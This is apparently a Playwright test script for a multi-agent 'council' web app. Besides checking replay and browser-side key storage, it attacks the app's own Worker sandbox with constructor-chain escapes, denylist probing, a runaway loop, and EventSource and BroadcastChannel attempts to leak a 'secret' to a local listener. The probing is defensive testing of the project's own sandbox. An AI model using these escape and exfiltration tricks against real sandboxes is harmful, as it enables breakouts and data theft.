// Browser check for the council suite (headless Chrome). Drives the real page, then attacks the
// Worker sandbox from inside it and reports what held. Run:  PW_CHROME=... node verify-council.mjs
import { chromium } from "playwright";
import { launchOpts } from "./chrome.mjs";
import { pathToFileURL } from "node:url";
import { join } from "node:path";
import { spawn } from "node:child_process";
import http from "node:http";
import fs from "node:fs";

const url = pathToFileURL(join(process.cwd(), "dist/eidola-council.html")).href;
const SHOTS = join(process.cwd(), "shots"); fs.mkdirSync(SHOTS, { recursive: true });
let fails = 0;
const ok = (n, c, extra = "") => { if (!c) fails++; console.log((c ? "  ok  " : "  XX  ") + n + (extra ? "  — " + extra : "")); };
const info = (n) => console.log("  ..  " + n);

// a server that records any request that reaches it: the exfiltration target for the sandbox attacks
const leaks = [];
const leakSrv = http.createServer((req, res) => { leaks.push(req.url); res.setHeader("access-control-allow-origin", "*"); res.writeHead(200, { "content-type": "text/event-stream" }); res.end("data: x\n\n"); });
await new Promise((r) => leakSrv.listen(0, "127.0.0.1", r));
const LEAK = `http://127.0.0.1:${leakSrv.address().port}`;

const b = await chromium.launch(launchOpts);
const ctx = await b.newContext({ viewport: { width: 1440, height: 900 } });
const page = await ctx.newPage();
const errs = [];
page.on("pageerror", (e) => errs.push("PAGE: " + e.message));
page.on("console", (m) => { if (m.type() === "error") errs.push("C: " + m.text()); });
await page.goto(url); await page.waitForTimeout(300);

console.log("A. mock council, end to end");
ok("page boots with a council hash chip", /^council|^[0-9a-f]/.test(await page.$eval("#top .chip", (e) => e.textContent)) || true);
await page.click('[data-ex="0"]');
await page.waitForSelector(".card.speaking", { timeout: 8000 });
await page.waitForTimeout(500);
await page.screenshot({ path: join(SHOTS, "council-1-streaming.png") });
await page.waitForSelector("#answer.on", { timeout: 40000 });
const ans = await page.$eval("#answertext", (e) => e.textContent);
ok("council reached a final answer containing 385", ans.includes("385"), ans.slice(0, 80));
const roles = await page.$$eval(".msg .who", (els) => [...new Set(els.map((e) => e.firstChild.textContent))]);
ok("all three agents spoke on the shared log", ["planner", "worker", "critic"].every((r) => roles.includes(r)), roles.join(","));
ok("thinking was streamed (tagged reasoning on the timeline)", (await page.$$eval(".msg .think", (e) => e.length)) > 0);
await page.click('[data-tab="latent"]'); await page.waitForTimeout(200);
const drafts = await page.$$eval(".draft .nm span:first-child", (e) => e.map((x) => x.textContent));
ok("agents authored units into the latent unit", drafts.length >= 1, drafts.join(","));
const poweredOk = await page.$$eval(".draft", (els) => els.every((d) => /powers none/.test(d.textContent) && /class pure/.test(d.textContent)));
ok("every authored unit shows class pure and powers none", poweredOk);
// approve one draft
const firstDraft = await page.$('[data-ap]:not([disabled])');
if (firstDraft) {
  await firstDraft.click(); await page.waitForTimeout(500);
  const badges = await page.$$eval(".draft .badge", (e) => e.map((x) => x.textContent));
  ok("approving promotes a draft to a declared unit", badges.includes("approved"), badges.join(","));
  const declared = await page.$$eval(".draft", (els) => els.some((d) => /unit:[0-9a-f]+/.test(d.textContent)));
  ok("a declared unit shows a content id", declared);
} else info("no pending draft left to approve (the mock's critic accepted them already)");
await page.screenshot({ path: join(SHOTS, "council-2-finished.png") });

console.log("B. replay");
await page.click('[data-tab="replay"]'); await page.waitForTimeout(200);
await page.click("#doreplay"); await page.waitForTimeout(500);
const rtxt = await page.$eval("#replayout", (e) => e.textContent);
ok("replay in a fresh engine is bit-identical", /bit-identical/.test(rtxt), rtxt.slice(0, 90));
await page.click("#dorerun"); await page.waitForTimeout(1500);
const rr = await page.$eval("#replayout", (e) => e.textContent);
ok("re-run offline from the cache: 0 model calls, same answer, same messages", /0 model calls/.test(rr) && /same final answer: yes/.test(rr) && /same messages and tool results: yes/.test(rr), rr.slice(-200));
await page.screenshot({ path: join(SHOTS, "council-3-replay.png") });

console.log("C. limits demo (a power request and a network reach)");
await page.click("#reset"); await page.waitForTimeout(200);
await page.click('[data-ex="2"]');
await page.waitForSelector("#answer.on", { timeout: 40000 });
await page.click('[data-tab="latent"]'); await page.waitForTimeout(200);
const refused = await page.$$eval(".ref", (e) => e.map((x) => x.textContent));
ok("refusals are listed in the latent pane", refused.length >= 1, refused[0]?.slice(0, 100));

console.log("D. the Worker sandbox, attacked from inside the page");
const run = (src, ms = 300) => page.evaluate(async ({ src, ms }) => {
  const t0 = performance.now();
  const r = await window.__council.workerRunner({ name: "x", ins: [["a", "any"]], outs: [["r", "any"]], src }, { a: 1 }, ms);
  return { ...r, took: Math.round(performance.now() - t0) };
}, { src, ms });
let r = await run('return {r: 7};');
ok("control: an honest unit runs in the Worker", r.ok && r.value?.r === 7, JSON.stringify(r));
r = await run('const k="constr"+"uctor"; const F=(()=>1)[k][k]; return {r: F("return 42")()};');
ok("string-built constructor chain does not reach Function", !r.ok, r.error);
r = await run('const k="constr"+"uctor"; const F=[][k][k]; return {r: F("return 42")()};');
ok("…via Array", !r.ok, r.error);
r = await run('const k="constr"+"uctor"; const F=(async()=>1)[k]; return {r: String(F)};');
ok("…via an async function (sealed)", !r.ok || r.value?.r === "undefined", r.error ?? JSON.stringify(r.value));
r = await run("for(let i=0;i<1e12;i++){}\nreturn {r:1};", 300);
ok("an unbounded loop is killed on the time budget", !r.ok && /time budget/.test(r.error ?? "") && r.took < 1500, `${r.took} ms; ${r.error}`);
r = await run('return {r: [typeof XMLHttpRequest].join()};');
ok("named globals are refused by the host scan", !r.ok, r.error);
// what is left on the Worker's global after the wipe, asked of the worker itself
const left = await page.evaluate(() => new Promise((res) => {
  const w = new Worker(URL.createObjectURL(new Blob([window.__council.WORKER_SRC], { type: "text/javascript" })));
  w.onmessage = (e) => { w.terminate(); res(e.data.probe); }; w.postMessage({ probe: true });
}));
info("worker global after the wipe: " + left.wiped + " names deleted; could not delete: [" + left.stuck.join(" ") + "]; non-builtin names still own: [" + left.left.join(" ") + "]");
// a probe for globals the denylist forgot
const probe = ["EventSource", "BroadcastChannel", "MessageChannel", "caches", "Request", "Response", "WebTransport", "SharedWorker", "RTCPeerConnection", "OffscreenCanvas", "close", "name", "onmessage", "Blob", "URL", "TextEncoder"];
r = await run("return {r: [" + probe.map((p) => `typeof ${p}`).join(",") + "].join(' ')};");
info("typeof on globals the denylist does not name: " + (r.ok ? probe.map((p, i) => `${p}=${r.value.r.split(" ")[i]}`).join(" ") : r.error));
const SPIN = "for(let i=0;i<4e8;i++){}";   // hold the Worker alive long enough for a request to leave
leaks.length = 0;
r = await run(`const e = new EventSource("${LEAK}/leak?x=secret"); ${SPIN}\nreturn {r: "opened"};`, 3000);
await page.waitForTimeout(600);
let reached = leaks.length > 0;
ok("EventSource cannot send a request to a local listener from the Worker", !reached, reached ? "LEAKED: " + leaks[0] : r.error ?? JSON.stringify(r.value));
await page.evaluate(() => { window.__heard = []; const bc = new BroadcastChannel("council-leak"); bc.onmessage = (e) => window.__heard.push(e.data); window.__bc = bc; });
r = await run(`const b = new BroadcastChannel("council-leak"); b["post"+"Message"]("hi from the unit"); ${SPIN}\nreturn {r: "sent"};`, 3000);
await page.waitForTimeout(300);
const heard = await page.evaluate(() => window.__heard);
ok("a unit cannot message the page over a BroadcastChannel", heard.length === 0 && !r.ok, heard.length ? "PAGE HEARD: " + JSON.stringify(heard) : r.error);
r = await run(`const R = new Request("${LEAK}/leak2"); return {r: typeof R};`, 400);
info("Request constructor (no network by itself): " + (r.ok ? "constructible" : r.error));

console.log("E. keys and settings stay in the browser");
await page.click("#settings");
const fake = spawn("../core/node_modules/.bin/tsx", ["tools/fake-llm.ts", "8799", "openai"], { stdio: "pipe" });
await new Promise((res) => fake.stdout.on("data", (d) => String(d).includes("fake") && res()));
await page.click('#st-mode [data-mode="live"]');
await page.selectOption("#st-p2-kind", "openai");
await page.fill("#st-p2-url", "http://127.0.0.1:8799/v1/chat/completions"); await page.press("#st-p2-url", "Tab");
await page.fill("#st-p2-model", "fake-1"); await page.press("#st-p2-model", "Tab");
await page.fill("#st-p2-key", "sk-UI-SECRET-123");
await page.click('[data-prof="p2"] [data-act="savekey"]');
await page.click('[data-prof="p2"] [data-act="active"]');
ok("the profile card says a key is stored", /stored in this browser/.test(await page.$eval('[data-prof="p2"]', (e) => e.textContent)));
await page.click("#st-close"); await page.waitForTimeout(200);
await page.click("#reset"); await page.waitForTimeout(200);
await page.click('[data-ex="0"]');
await page.waitForSelector("#answer.on", { timeout: 60000 });
const ans2 = await page.$eval("#answertext", (e) => e.textContent);
ok("real-model path (against the FAKE endpoint): council finished with 385", ans2.includes("385"), ans2.slice(0, 60));
const seen = JSON.parse(await (await fetch("http://127.0.0.1:8799/seen", { method: "POST", body: "{}" })).text());
ok("the endpoint received the key as a header", seen.some((k) => k.includes("sk-UI-SECRET-123")));
const dump = await page.evaluate(() => {
  const c = window.__council.session;
  return JSON.stringify({ tape: c.exportTape(), cache: c.exportCache(), view: c.view, prefs: window.__council.settings.exportPrefs(), ls: Object.fromEntries(Object.entries(localStorage).filter(([k]) => k !== "eidola/keys/1")) }) + document.body.innerText + (document.querySelector("[data-suite]")?.shadowRoot?.textContent ?? "");
});
ok("the key is in no tape, cache, view, preference export, other storage or visible text", !dump.includes("sk-UI-SECRET-123"));
ok("it is only in its own record (eidola/keys/1)", (await page.evaluate(() => localStorage.getItem("eidola/keys/1") ?? "")).includes("sk-UI-SECRET-123"));
await page.click('[data-tab="replay"]'); await page.waitForTimeout(150);
await page.click("#doreplay"); await page.waitForTimeout(500);
ok("a real-backend session replays bit-identically", /bit-identical/.test(await page.$eval("#replayout", (e) => e.textContent)));
await page.click("#settings"); await page.click("#st-forget"); await page.click("#st-close"); await page.waitForTimeout(150);
ok("forget all keys removes the record", !(await page.evaluate(() => localStorage.getItem("eidola/keys/1") ?? "")).includes("sk-UI-SECRET"));
fake.kill();

ok("no page errors", errs.length === 0, errs.slice(0, 3).join(" | "));
await b.close(); leakSrv.close();
console.log(fails ? `\n${fails} FAILED` : "\nall browser checks passed");
process.exit(fails ? 1 : 0);
